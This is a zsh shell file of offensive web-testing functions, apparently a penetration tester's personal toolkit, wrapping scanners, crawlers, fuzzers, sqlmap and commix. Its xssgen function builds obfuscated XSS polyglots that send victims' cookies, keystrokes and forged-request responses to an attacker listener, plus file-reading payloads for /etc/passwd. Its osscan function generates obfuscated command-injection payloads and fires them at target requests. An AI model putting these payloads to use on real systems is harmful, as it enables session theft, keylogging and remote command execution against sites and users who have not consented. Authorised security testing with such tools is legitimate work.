techscan(){
        salt=$(openssl rand -hex 4)
        host=$(echo $1 | unfurl format %d)
        port=$(echo $1 | unfurl format %P)
        cur=$(pwd)

        echo -e "\n[+] HTTPX FINGERPRINTING\n"
        echo $1 | httpx -sc -cl -ct -fr -efqdn -ip -td -cpe -title -pipeline -http2 -ws -vhost -asn -location -server -cdn -cname -tls-grab -silent -json | jq

        echo -e "\n[+] GET REQUEST\n"
        curl -kisSL -D - $1 -o /dev/null

        echo -e "\n[+] HEAD REQUEST\n"
        curl -kisLX HEAD $1

        echo -e "\n[+] OPTIONS REQUEST\n"
        curl -kisSLX OPTIONS -D - $1 -o /dev/null

        echo -e "\n[+] TRACE REQUEST\n"
        curl -kisSLX TRACE -D - $1 -o /dev/null

        echo -e "\n[+] TRACK REQUEST\n"
        curl -kisSLX TRACK -D - $1 -o /dev/null

        echo -e "\n[+] HTTP SECURITY HEADERS\n"
        hauditor -t $1 | awk '/Analyzing/{f=1;next} f'

        echo -e "\n[+] IIS SHORT SCANNING\n"
        sns -u $1 --check > /tmp/sns_$host && chk=$(cat /tmp/sns_$host | grep -v "Target is not vulnerable")
        if [[ ! -z $chk ]]; then
            sns -u $1 -t 15
        fi

        echo -e "\n[+] WebDAV CONNECTION\n"
        davtest -url $1 -cleanup -nocreate

        echo -e "\n[+] JS LIBRARIES\n"
        retire-site-scanner $1

        echo -e "\n[+] NUCLEI HTTP SCANNING\n"
        nuclei -t http/ -headless -no-httpx -es info -silent -u $1

        if [[ $(echo $1 | unfurl format %s) == "https" ]]; then
            echo -e "\n[+] SSL SCANNING\n"
            mkdir -p /tmp/sslpwn_$host && cd /tmp/sslpwn_$host
            sslpwn --scan --no-vpn $1 2>/dev/null >/dev/null
            if [[ ! -z $port ]]; then
                cat ./reports/${host}_${port}/report.txt
            else
                cat ./reports/$host/report.txt
            fi
            cd $cur && echo "\n"
        fi

        echo -e "\n[+] NIKTO SCANNING\n"
        nikto -h $host:$port -ask=no -Tuning 1 2 3 5 b d

        echo -e "\n[+] NMAP HTTP SCANNING\n"
        sudo nmap -sV -Pn --disable-arp-ping -g 53 --script="http-* and not brute" -p$port $host
}

crawl() {
    echo -e "------------------WEB CRAWLING----------------------\n"
    dom=$(echo $1 | unfurl format %d)

    salt=$(openssl rand -hex 4)
    is_ip=$(echo $dom | grep -Eo '([0-9]{1,3}\.){3}[0-9]{1,3}')
    if [[ -z $is_ip ]]
    then
        root_dom=$(echo $dom | awk -F"." '{print $(NF-1)"."$NF}')
    else
        root_dom=$dom
    fi
    echo -e "\n[+] CRAWLING URL \"$1\" AND SAVING RESULTS IN \"CRAWLING_$dom\" FOLDER (DEPTH 2)\n"
    katana -up &> /dev/null
    mkdir -p CRAWLING_$dom && cd CRAWLING_$dom
    cur=$(pwd)
    if [[ -z $2 ]]
    then
        katana -u $1 -d 2 -ef jpg,jpeg,gif,css,tif,tiff,png,ttf,woff,woff2,ico,avif -ob -or -jc -jsl -kf all -fx -nc -j -o crawled_${dom}_${salt}.txt -silent &> /dev/null || true
    else
        read logout_path\?"- Input logout endpoint to avoid crawling (eg /account-logout): "
        katana -u $1 -d 2 -H "Cookie: $2" -cos "${logout_path}(/|$|\?)" -ef jpg,jpeg,gif,css,tif,tiff,png,ttf,woff,woff2,ico,avif -ob -or -jc -jsl -kf all -fx -nc -j -o crawled_${dom}_${salt}.txt -silent &> /dev/null || true
    fi

    echo -e "\n[+] EXTRACTING VALID ENDPOINTS\n"
    if [[ -f crawled_${dom}_${salt}.txt ]]
    then
        jq -r '.request.endpoint // empty' crawled_${dom}_${salt}.txt 2>/dev/null | grep $root_dom | grep -vE '\.js($|\?)' | grep -v ? | tr -d '"' | anew -q endpoints_$dom.txt || true
    fi
    [[ -f endpoints_$dom.txt ]] || : > endpoints_$dom.txt
    cat endpoints_$dom.txt 2>/dev/null || true

    echo -e "\n[+] EXTRACTING GET QUERIES\n"
    if [[ -f crawled_${dom}_${salt}.txt ]]
    then
        jq -r '.request.endpoint // empty' crawled_${dom}_${salt}.txt 2>/dev/null | tr -d '"' | grep $root_dom | grep ? 2>/dev/null | anew -q queries_$dom.txt || true
    fi
    [[ -f queries_$dom.txt ]] || : > queries_$dom.txt
    cat queries_$dom.txt 2>/dev/null || true

    echo -e "\n[+] EXTRACTING FORMS\n"
    if [[ -f crawled_${dom}_${salt}.txt ]]
    then
        jq '.response.forms // empty' crawled_${dom}_${salt}.txt 2>/dev/null | grep $root_dom | tee forms_$dom.txt || true
    fi
    [[ -f forms_$dom.txt ]] || : > forms_$dom.txt
    cat forms_$dom.txt 2>/dev/null || true

    echo -e "\n[+] EXTRACTING DOMAINS\n"
    cat crawled_${dom}_${salt}.txt| jq '.request.endpoint' | tr -d '"' | unfurl format %d | grep $root_dom | sort -u

    echo -e "\n[+] EXTRACTING JS FILES\n"
    if [[ -f crawled_${dom}_${salt}.txt ]]
    then
        jq -r '.request.endpoint // empty' crawled_${dom}_${salt}.txt 2>/dev/null | grep $root_dom | grep -E '\.js($|\?)' 2>/dev/null | tr -d '"' | anew -q js_files_$dom.txt || true
    fi
    [[ -f js_files_$dom.txt ]] || : > js_files_$dom.txt
    cat js_files_$dom.txt 2>/dev/null || true

    echo -e "\n[+] EXTRACTING EXTRA PATHS FROM JS FILES\n"
    while read jsuri; do curl -ksL $jsuri | rg -oN "[\"'\`]((/|(\.\.?/)+)[^/\"'\`\s][^\"'\`\s]*|(https?:)?//([a-z0-9-]+\.)*${root_dom//./[.]}([/?#:][^\"'\`\s]*)?)[\"'\`]" | sed -E 's/^.//;s/.$//' | grep -v "}\|<\|\!\|*\|\\$\|,\|(\|)\|>" | anew -q js_links_$dom.txt; done < js_files_$dom.txt
    cat js_links_$dom.txt

    echo -e "\n[+] SEARCHING CREDENTIALS IN JS FILES...\n"
    mkdir -p JS_STORED_FILES
    while IFS= read -r jsuri; do
        jsuri=${jsuri%$'\r'}                            # strip CR from CRLF files
        [[ -z $jsuri ]] && continue                     # skip blank / trailing line
        out="JS_STORED_FILES/${jsuri#*://}"                      # drop scheme
        out=${out%%[?#]*}                               # drop ?query / #fragment
        out=$(print -rn -- "$out" | tr -c 'A-Za-z0-9._/-' '_')
        mkdir -p "${out:h}"
        curl -ksL --fail -- "$jsuri" | js-beautify > "$out"
    done < js_files_$dom.txt
    trufflehog filesystem JS_STORED_FILES 2>/dev/null
}

# Extension Selector Function
select_extension() {
  local options=(
    [1]='.php,.inc,.txt,.html'
    [2]='.asp,.aspx,.ashx,.asmx'
    [3]='.jsp,.java,.class,.do,.action,.war'
    [4]='.cgi,.pl,.bat,.sh,.cmd'
    [5]='.log,.txt,.json,.xml,.html,.js,.pcap'
    [6]='.pem,.scr.,.der,.cert,.key,.crt,.pfx'
    [7]='.bak,.old,.tmp,.env,.wadl,.git'
    [8]='.zip,.tar,.tar.gz,.gz,.7z,.rar,.bz2,.gzip,.sqlite,.sql,.db,.kbdx'
    [9]='.vhd,.vmdk,.vhdx,.img,.iso'
    [10]='.doc,.docx,.xls,.xlsx,.pdf,.ppt,.odt,.ost'
    [11]='.exe,.dll,.jar,.apk'
  )

  print -P "%F{blue}Select file extension group:%f"
  for k v in "${(@kv)options}"; do
    print -P "%F{green}$k)%f $v"
  done

  local choice
  while true; do
    read -r "choice?Enter your choice [1-${#options}]: "
    case $choice in
      [1-5])
        ext=$options[$choice]
        print -P "%F{green}Selected:%f $ext"
        return 0
        ;;
      6)
        read -r "ext?Enter custom extensions (comma-separated): "
        print -P "%F{green}Custom set:%f $ext"
        return 0
        ;;
      *)
        print -P "%F{red}Invalid selection! Please try again.%f"
        ;;
    esac
  done
}

# Extension Fuzzing
extfuzz(){
    select_extension
    echo -e "\n--------------------RECURSIVE EXTENSION FUZZING------------------\n"
    ffuf -H "Cookie: $cookie" -mc all -fc 400,503,429,404,500 -ac -acs advanced -r -ic -u $1/FUZZ -c -t 15 -w /home/damuna/wordlists/filenames.txt -e $ext

    echo -e "\n--------------------NON RECURSIVE EXTENSION FUZZING------------------\n"
    ffuf -H "Cookie: $cookie" -mc all -fc 400,503,429,404,500 -ac -acs advanced -ic -u $1/FUZZ -c -t 15 -w /home/damuna/wordlists/filenames.txt -e $ext 
}

dirfuzz(){
    echo -e "-----------------DIRECTORY FUZZING------------------\n"
    dom=$(echo $1 | unfurl format %d)

    echo -e "\n[+] SEARCHING FILES / DIRECTORIES\n"
    feroxbuster --auto-tune --quiet -E -B -g -C 404 --scan-dir-listings -n -r -k --unique -A -w ~/WORDLISTS/sorted_content_seclists.txt -u $1
}

#TMUX web scan
webenum() {
  read -r cookie\?"INPUT SESSION COOKIE IF NEEDED (KEY1=VAL1;KEY2=VAL2): "
  if [[ -z $cookie ]]; then
    cookie="rand=rand"
  fi

  dom=$(openssl rand -hex 12)

  tmux new-session -d -s "$dom" -n "$1" "source ~/.zshrc; techscan $1; read"
  tmux split-window -h -t "$dom:0.0" "source ~/.zshrc; dirfuzz $1 $cookie; read"
  tmux split-window -h -t "$dom:0.1" "source ~/.zshrc; crawl $1 $cookie; read"
  tmux split-window -v -t "$dom:0.2" "source ~/.zshrc; extfuzz $1 $cookie; read"
  tmux select-layout -t "$dom" tiled
  tmux attach -t "$dom"
}


# Virtual Host discovery
vhost(){
	dom=$(echo $1 | unfurl format %d) 
	port=$(echo $1 | unfurl format %P) 
	scheme=$(echo $1 | unfurl format %s) 
	[ -z "$port" ] && pport=""  || pport=":$port" 
	base_url="$scheme://$dom$pport" 

    echo -e "\n[+] SEARCHING VIRTUAL HOSTS ON \"$base_url\"\n"
	ffuf -s -ic -mc all -ac -acs advanced -u "$base_url" -c -w ~/WORDLISTS/sorted_dns_seclists.txt -H "Host: FUZZ.$dom$pport" | while read line
	do
		echo "$scheme://$line.$dom$pport"
	done
}

# GET/POST/Header discovery
paramscan(){
    echo "\nX8 SEARCH (GET / POST)\n"
    x8 -u $1 -X GET POST -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt

    echo -e "\nX8 SEARCH (JSON POST)\n"
    x8 -u $1 -X POST -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -t json
}

# Wordpress Scanner
wordscan(){
    wpscan --update
    wpscan --api-token $wp_scan_api --url $1 --enumerate u,vp,vt,tt,cb,dbe --throttle 500 --plugins-detection aggressive --plugins-version-detection aggressive --detection-mode aggressive --force --random-user-agent --rua --disable-tls-checks --no-banner 
}

sqlscan(){
    read -r param\?"[+] INPUT PARAMETER NAME TO TEST (BLANK FOR ALL / USE * MARKERS INSIDE REQUEST): "
    read -r technique\?"[+] INPUT INJECTION TECHNIQUES TO TRY (BESQUT): "
    if [[ -z $param ]]; then
        echo -e "----------------------------------"
        cat $1
        echo -e "----------------------------------"
        echo -e "sqlmap -r $1 --level 5 --risk 3 --batch --random-agent --threads 10 --dbs --banner --fingerprint --current-user --is-dba --privileges --roles --no-cast --no-escape --technique=$technique --flush-session --fresh-queries --answers='optimize=Y'"
        echo -e "----------------------------------"
        sqlmap -r $1 --level 5 --risk 3 --batch --random-agent --threads 10 --dbs --tamper=charencode,equaltolike,space2*,between,if2case,hex2char --banner --fingerprint --current-user --is-dba --privileges --roles --no-cast --no-escape --technique=$technique --flush-session --fresh-queries --answers='optimize=Y'
    else
        echo -e "----------------------------------"
        cat $1
        echo -e "----------------------------------"
        echo "sqlmap -r $1 --level 5 --risk 3 --batch --random-agent --threads 10 --dbs --banner --current-user --is-dba --privileges --roles --fingerprint --no-cast --no-escape -p $param --technique=$technique --flush-session --fresh-queries --answers='optimize=Y'"
        echo -e "---------------------------------"
        sqlmap -r $1 --level 5 --risk 3 --batch --random-agent --threads 10 --dbs --banner --fingerprint --current-user --is-dba --privileges --roles --no-cast --no-escape -p $param --technique=$technique --flush-session --fresh-queries --answers='optimize=Y'
    fi
}

# XSS Exploit generator using obfuscated polyglot
xssgen() {
    read -r collab_dom\?"[+] INPUT \"[IP]:[PORT]\" LISTENER STRING: "
    read -r lfi\?"[+] INPUT FILE PATH TO READ VIA LFI: "

    echo -e "\n[+] COOKIE STEALING / CALLBACK PoC\n"
    b64_cookie=$(echo "fetch('http://$collab_dom/foo?cookie='+btoa(document.cookie));" | base64 -w0)
    echo "jaVasCript:/*-/*\`/*\\\\\`/*'/*\"/**/(/**/OnFOCus=\\\\u0065val(atob('$b64_cookie')) AuTOFOcus TabINDEx=1)//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--\!>\\\\x3cA/<A/oNFoCUs=\\\\u0065val(atob('$b64_cookie')) AuTOFocus TaBIndeX=1//>\\\\x3e" | tee ~/WORDLISTS/bxss_payload.txt

    echo -e "\n[+] KEY LOGGING\n"
    b64_key=$(echo "document.onkeypress=e=>fetch('http://$collab_dom/foo?keystroke='+e.key)" | base64 -w0)
    echo "jaVasCript:/*-/*\`/*\\\\\`/*'/*\"/**/(/**/OnFOCus=\\\\u0065val(atob('$b64_key')) AuTOFOcus TabINDEx=1)//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--\!>\\\\x3cA/<A/oNFoCUs=\\\\u0065val(atob('$b64_key')) AuTOFocus TaBIndeX=1//>\\\\x3e"

    echo -e "\n[+] REFLECTED LFI / SSRF\n"
    echo "1) '\"><script>var x=new XMLHttpRequest();x.onreadystatechange=function(){if(x.readyState==4)document.write(x.responseText)};x.open(\"GET\",\"file://$lfi\",false);x.send(null);</script>"
    echo -e "\n"
    echo "2) <iframe src='file:///etc/passwd' width='1000' height='1000'></iframe>"

    echo ""
    read -r req\?"[+] XHR FORGERY (Input raw request file to hijack - Blank to skip): "
    if [[ -f $req ]]; then
        read -r cross\?"[+] IS THE REQUEST CROSS-DOMAIN? (Y/N): "
        method=$(head -n 1 $req | awk '{print $1}')
        pth=$(head -n 1 $req | awk '{print $2}')
        host=$(grep ^Host $req | awk '{print $2}')
        content_type=$(grep ^Content-Type $req | awk '{print $2}')
        post_data=$(awk 'BEGIN {p=0} /^$/ {p=1; next} p {printf "%s", $0}' $req | tr -d ' ')
        xhr_url="http://${host}${pth}"

        cross=""
        if [[ $cross =~ [yY] ]]; then
            cross="x.withCredentials = true;"
        fi

        if [[ $method == "GET" ]]; then
            b64_key=$(echo "var x=new XMLHttpRequest();${cross}x.onreadystatechange=function(){if(x.readyState==4)fetch(\"http://$collab_dom/foo?response\"+btoa(x.responseText))};x.open(\"$method\",\"$xhr_url\",false);x.send(null);")
        fi
        if [[ $method == "POST" ]]; then
            b64_key=$(echo "var x=new XMLHttpRequest();${cross}x.onreadystatechange=function(){if(x.readyState==4)fetch(\"http://$collab_dom/foo?response\"+btoa(x.responseText))};x.open(\"$method\",\"$xhr_url\",false);x.setRequestHeader('Content-type','$content_type');x.send('$post_data');")
        fi
        echo -e "----------------------------------"
        echo -e "$b64_key"
        echo -e "----------------------------------"
        echo -e "\n[+] XHR FORGERY\n"
        b64_xhr=$(echo $b64_key | base64 -w0)
        echo -e "jaVasCript:/*-/*\`/*\\\\\`/*'/*\"/**/(/**/OnFOCus=\\\\u0065val(atob('$b64_xhr')) AuTOFOcus TabINDEx=1)//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--\!>\\\\x3cA/<A/oNFoCUs=\\\\u0065val(atob('$b64_xhr')) AuTOFocus TaBIndeX=1//>\\\\x3e"
    fi
}

# OS Injection Linux Fuzzer
osscan(){
    rm ./os_injection.txt
    read -r cmd\?"[+] INPUT COMMAND TO EXECUTE: "
    read -r regex\?"[+] INPUT RESPONSE CONFIRMATION STRING (BLANK IF BLIND): "

    bin=$(echo "$cmd" | awk '{print $1}')
    echo "rev" | sed 's/./&$()/1' >> /tmp/rev_mangle.txt
    echo "rev" | sed 's/./&$@/1' >> /tmp/rev_mangle.txt
    echo "rev" | sed "s/./&\'\'/1" >> /tmp/rev_mangle.txt
    echo "rev" | sed "s/./&\"\"/1" >> /tmp/rev_mangle.txt

    while read rev; do
        revstr="$rev<<<'$(echo "$cmd" | rev)'"
        echo "\$($revstr)" >> ~/wordlists/OS_INJECTION/payloads.txt
        echo "\`$revstr\`" >> ~/wordlists/OS_INJECTION/payloads.txt
    done < /tmp/rev_mangle.txt
    rm /tmp/rev_mangle.txt

    echo "xxd" | sed 's/./&$()/1' >> /tmp/xxd_mangle.txt
    echo "xxd" | sed 's/./&$@/1' >> /tmp/xxd_mangle.txt
    echo "xxd" | sed "s/./&\'\'/1" >> /tmp/xxd_mangle.txt
    echo "xxd" | sed "s/./&\"\"/1" >> /tmp/xxd_mangle.txt
    echo "\$(rev<<<xxd)" >> /tmp/xxd_mangle.txt
    while read xxd; do
        echo "\$($xxd -r -ps<<<$(echo -n "$cmd" | hexdump -ve '/1 "%02x"'))" >> ~/wordlists/OS_INJECTION/payloads.txt
        echo "\`$xxd -r -ps<<<$(echo -n "$cmd" | hexdump -ve '/1 "%02x"')\`" >> ~/wordlists/OS_INJECTION/payloads.txt
        echo "{$xxd,-r,-ps,<<<,$(echo -n "$cmd" | hexdump -ve '/1 "%02x"')}" >> ~/wordlists/OS_INJECTION/payloads.txt
    done < /tmp/xxd_mangle.txt
    rm /tmp/xxd_mangle.txt

    echo "$cmd" | sed 's/./&$()/1' >> /tmp/cmd_mangle.txt
    echo "$cmd" | sed 's/./&$@/1' >> /tmp/cmd_mangle.txt
    echo "$cmd" | sed "s/./&\'\'/1" >> /tmp/cmd_mangle.txt
    echo "$cmd" | sed "s/./&\"\"/1" >> /tmp/cmd_mangle.txt
    while read cmdp; do
        echo "$cmdp" >> ~/wordlists/OS_INJECTION/payloads.txt
        echo "\$($cmdp)" >> ~/wordlists/OS_INJECTION/payloads.txt
        echo "\`$cmdp\`" >> ~/wordlists/OS_INJECTION/payloads.txt
        echo "{$(echo $cmdp | sed -e "s/ /,/g")}" >> ~/wordlists/OS_INJECTION/payloads.txt
    done < /tmp/cmd_mangle.txt
    rm /tmp/cmd_mangle.txt

    while read sp; do
        cat ~/wordlists/OS_INJECTION/payloads.txt | sed "s/ /$sp/g" >> ~/wordlists/OS_INJECTION/payloads.txt
    done < ~/wordlists/OS_INJECTION/spaces.txt
    cat ~/wordlists/OS_INJECTION/payloads.txt | sed -e "s/\//\$\{PATH:0:1\}/g" >> ~/wordlists/OS_INJECTION/payloads.txt

    while read sp; do
        while read sep; do
            while read payload; do
                echo "$sp$sep$sp$payload" >> os_injection.txt
                echo "$sp$sep$sp$payload$sp#" >> os_injection.txt
            done < ~/wordlists/OS_INJECTION/payloads.txt
        done < ~/wordlists/OS_INJECTION/separators.txt
    done < ~/wordlists/OS_INJECTION/spaces.txt
    rm ~/wordlists/OS_INJECTION/payloads.txt
    
    cat os_injection.txt | sort -u | shuf >t; mv t os_injection.txt
    if [[ ! -z $regex ]]; then
        echo -e "\n[+] FUZZING REQUEST \"$1\" AND MATCHING RESPONSE FOR \"$regex\""
        ffuf -r -request $1 --request-proto http -w os_injection.txt -s -mr $regex
    else
        echo -e "\n[+] FUZZING REQUEST \"$1\""
        ffuf -r -request $1 --request-proto http -w os_injection.txt -s
    fi

    echo -e "\n[+] TESTING REQUEST \"$1\" FOR OS INJECTION USING COMMIX"
    cur=$(pwd)
    cd /home/damuna/tools/commix
    python3 commix.py --update
    python3 commix.py -r $cur/$1 --flush-session --mobile --purge --current-user --level=3 --tamper=backslashes,backticks,base64encode,caret,dollaratsigns,doublequotes,multiplespaces,nested,printf2echo,randomcase,rev,singlequotes,slash2env,sleep2timeout,sleep2usleep,space2htab,space2ifs,space2plus,space2vtab
    cd $cur
}

# GET Query fuzzing
paramfuzz(){
    echo -e "\n[+] FUZZING QUERY \"$1\" USING NUCLEI DAST TEMPLATES\n"
    if [[ ! -f $1 ]]; then
        nuclei -headless -dast -t dast/ -u $1
    else
        nuclei -headless -ss template-spray -dast -t dast/ -l $1
    fi
}

# Web Server Path Generator
generate_web_paths() {
    if [[ $# -eq 0 ]]; then
        echo "Usage: generate_web_paths <server_type> [domain] [output_file]"
        echo "Supported servers: apache, nginx, lighttpd, tomcat, iis, caddy, all"
        return 1
    fi
    
    local server_type="$1"
    local domain="${2:-}"
    local output_file="${3:-web_paths.txt}"
    
    > "$output_file"
    
    local bases=("/usr/local/etc" "/etc" "/opt" "/usr/local")
    
    case "$server_type" in
        apache)
            {
            local apache_dirs=("httpd" "apache" "apache2" "apache24")
            local main_configs=("httpd.conf" "apache2.conf" "ports.conf")
            local site_configs=("000-default.conf" "default.conf" "default-ssl.conf")
            
            if [[ -n "$domain" ]]; then
                site_configs+=("${domain}.conf" "ssl-${domain}.conf" "${domain}-ssl.conf" "vhost-${domain}.conf")
            fi
            
            for base in "${bases[@]}"; do
                for apache_dir in "${apache_dirs[@]}"; do
                    for config in "${main_configs[@]}"; do
                        echo "${base}/${apache_dir}/conf/${config}"
                        echo "${base}/${apache_dir}/${config}"
                    done
                    
                    echo "${base}/${apache_dir}/conf/vhosts/"
                    echo "${base}/${apache_dir}/conf/vhosts.d/"
                    echo "${base}/${apache_dir}/conf/extra/"
                    echo "${base}/${apache_dir}/conf/extra/httpd-vhosts.conf"
                    echo "${base}/${apache_dir}/vhosts/"
                    
                    for site_config in "${site_configs[@]}"; do
                        echo "${base}/${apache_dir}/conf/sites-enabled/${site_config}"
                        echo "${base}/${apache_dir}/conf/sites-available/${site_config}"
                        echo "${base}/${apache_dir}/sites-enabled/${site_config}"
                        echo "${base}/${apache_dir}/sites-available/${site_config}"
                    done
                    
                    if [[ -n "$domain" ]]; then
                        echo "${base}/${apache_dir}/logs/access_log"
                        echo "${base}/${apache_dir}/logs/error_log"
                        echo "/var/log/${apache_dir}/access.log"
                        echo "/var/log/${apache_dir}/error.log"
                    fi
                done
            done
            
            echo "/var/www/html/"
            if [[ -n "$domain" ]]; then
                echo "/var/www/${domain}/"
                echo "/home/*/public_html/${domain}/"
            else
                echo "/var/www/"
            fi
            echo "/srv/http/"
            echo "/home/*/public_html/"
            } >> "$output_file"
            ;;
        
        nginx)
            {
            local main_configs=("nginx.conf")
            local site_configs=("default" "default.conf" "default_ssl")
            
            if [[ -n "$domain" ]]; then
                site_configs+=("${domain}" "${domain}.conf" "ssl-${domain}.conf" "${domain}-le-ssl.conf")
            fi
            
            for base in "${bases[@]}"; do
                for config in "${main_configs[@]}"; do
                    echo "${base}/nginx/${config}"
                    echo "${base}/nginx/conf/${config}"
                done
                
                echo "${base}/nginx/conf.d/"
                echo "${base}/nginx/vhosts/"
                
                for site_config in "${site_configs[@]}"; do
                    echo "${base}/nginx/sites-enabled/${site_config}"
                    echo "${base}/nginx/sites-available/${site_config}"
                    echo "${base}/nginx/conf.d/${site_config}"
                    echo "${base}/nginx/vhosts/${site_config}"
                done
            done
            
            echo "/opt/nginx/conf/nginx.conf"
            echo "/opt/nginx/conf.d/"
            if [[ -n "$domain" ]]; then
                echo "/var/log/nginx/${domain}.access.log"
                echo "/var/log/nginx/${domain}.error.log"
                echo "/var/www/${domain}/"
            else
                echo "/var/log/nginx/access.log"
                echo "/var/log/nginx/error.log"
            fi
            echo "/usr/share/nginx/html/"
            echo "/srv/http/"
            } >> "$output_file"
            ;;
        
        lighttpd)
            {
            local lighttpd_configs=("lighttpd.conf")
            local vhost_configs=("simple-vhost.conf" "evhost.conf")
            
            if [[ -n "$domain" ]]; then
                vhost_configs+=("${domain}.conf")
            fi
            
            for base in "${bases[@]}"; do
                for config in "${lighttpd_configs[@]}"; do
                    echo "${base}/lighttpd/${config}"
                    echo "${base}/lighttpd/conf-available/${config}"
                done
                
                for vhost_config in "${vhost_configs[@]}"; do
                    echo "${base}/lighttpd/conf-available/${vhost_config}"
                    echo "${base}/lighttpd/conf-enabled/${vhost_config}"
                    echo "${base}/lighttpd/vhosts/${vhost_config}"
                done
                
                echo "${base}/lighttpd/vhosts.d/"
            done
            
            if [[ -n "$domain" ]]; then
                echo "/var/log/lighttpd/${domain}.access.log"
                echo "/var/www/${domain}/"
            else
                echo "/var/log/lighttpd/access.log"
                echo "/var/www/"
            fi
            echo "/srv/http/"
            } >> "$output_file"
            ;;
        
        tomcat)
            {
            local tomcat_dirs=("tomcat" "tomcat9" "tomcat8" "tomcat7" "tomcat85")
            local tomcat_configs=("server.xml" "web.xml" "context.xml")
            
            for base in "${bases[@]}"; do
                for tomcat_dir in "${tomcat_dirs[@]}"; do
                    for config in "${tomcat_configs[@]}"; do
                        echo "${base}/${tomcat_dir}/${config}"
                        echo "${base}/${tomcat_dir}/conf/${config}"
                    done
                    
                    echo "${base}/${tomcat_dir}/conf/Catalina/"
                    echo "${base}/${tomcat_dir}/conf/Catalina/localhost/"
                    echo "${base}/${tomcat_dir}/webapps/"
                    
                    if [[ -n "$domain" ]]; then
                        echo "${base}/${tomcat_dir}/conf/Catalina/localhost/${domain}.xml"
                        echo "${base}/${tomcat_dir}/webapps/${domain}/"
                        echo "${base}/${tomcat_dir}/webapps/${domain}/WEB-INF/web.xml"
                        echo "${base}/${tomcat_dir}/logs/${domain}.log"
                    else
                        echo "${base}/${tomcat_dir}/conf/Catalina/localhost/"
                        echo "${base}/${tomcat_dir}/webapps/"
                    fi
                done
            done
            
            echo "/opt/tomcat/conf/server.xml"
            if [[ -n "$domain" ]]; then
                echo "/var/log/tomcat*/${domain}.log"
            else
                echo "/var/log/tomcat*/catalina.out"
            fi
            echo "/var/lib/tomcat*/webapps/"
            } >> "$output_file"
            ;;
        
        iis)
            {
            echo "C:\\Windows\\System32\\inetsrv\\config\\applicationHost.config"
            echo "C:\\Windows\\System32\\inetsrv\\config\\schema\\"
            echo "C:\\inetpub\\wwwroot\\web.config"
            echo "C:\\inetpub\\logs\\LogFiles\\"
            
            if [[ -n "$domain" ]]; then
                echo "C:\\inetpub\\vhosts\\${domain}\\"
                echo "C:\\inetpub\\vhosts\\${domain}\\web.config"
                echo "C:\\inetpub\\wwwroot\\${domain}\\"
                echo "C:\\inetpub\\wwwroot\\${domain}\\web.config"
                echo "C:\\inetpub\\logs\\LogFiles\\W3SVC*\\${domain}.log"
            else
                echo "C:\\inetpub\\vhosts\\"
                echo "C:\\inetpub\\wwwroot\\"
            fi
            
            echo "C:\\Users\\*\\Documents\\IISExpress\\config\\applicationhost.config"
            } >> "$output_file"
            ;;
        
        caddy)
            {
            local caddy_configs=("Caddyfile")
            
            if [[ -n "$domain" ]]; then
                caddy_configs+=("${domain}.conf" "${domain}.caddy")
            fi
            
            for base in "${bases[@]}"; do
                for config in "${caddy_configs[@]}"; do
                    echo "${base}/caddy/${config}"
                    echo "${base}/caddy/conf.d/${config}"
                    echo "${base}/caddy/sites-enabled/${config}"
                    echo "${base}/caddy/sites-available/${config}"
                done
                echo "${base}/caddy/vhosts/"
            done
            
            echo "/opt/caddy/Caddyfile"
            echo "/home/caddy/Caddyfile"
            if [[ -n "$domain" ]]; then
                echo "/var/log/caddy/${domain}.log"
                echo "/var/www/${domain}/"
            else
                echo "/var/log/caddy/access.log"
            fi
            } >> "$output_file"
            ;;
        
        all)
            {
            echo "# General Web Server Discovery Paths"
            echo "/var/www/html/"
            echo "/var/www/"
            echo "/srv/http/"
            echo "/usr/share/nginx/html/"
            echo "/usr/local/www/"
            echo "/home/*/public_html/"
            echo "/home/*/www/"
            echo "/etc/httpd/"
            echo "/etc/apache2/"
            echo "/etc/nginx/"
            echo "/etc/lighttpd/"
            echo "/etc/tomcat*/"
            
            if [[ -n "$domain" ]]; then
                echo "/var/www/${domain}/"
                echo "/home/*/public_html/${domain}/"
                echo "/var/log/apache2/${domain}.log"
                echo "/var/log/nginx/${domain}.log"
                echo "/etc/letsencrypt/live/${domain}/"
                echo "/etc/ssl/certs/${domain}.crt"
                echo "/etc/ssl/private/${domain}.key"
            else
                echo "/var/log/apache2/"
                echo "/var/log/nginx/"
                echo "/etc/letsencrypt/live/"
            fi
            } >> "$output_file"
            
            local servers=("apache" "nginx" "lighttpd" "tomcat" "caddy")
            for server in "${servers[@]}"; do
                local temp_file=$(mktemp)
                generate_web_paths "$server" "$domain" "$temp_file"
                cat "$temp_file" >> "$output_file"
                rm -f "$temp_file"
            done
            ;;
        
        *)
            echo "Error: Unsupported server type '$server_type'" >&2
            echo "Supported servers: apache, nginx, lighttpd, tomcat, iis, caddy, all" >&2
            return 1
            ;;
    esac
    
    local line_count=$(wc -l < "$output_file" 2>/dev/null || echo "0")
    echo "Generated $line_count paths in: $output_file"
}

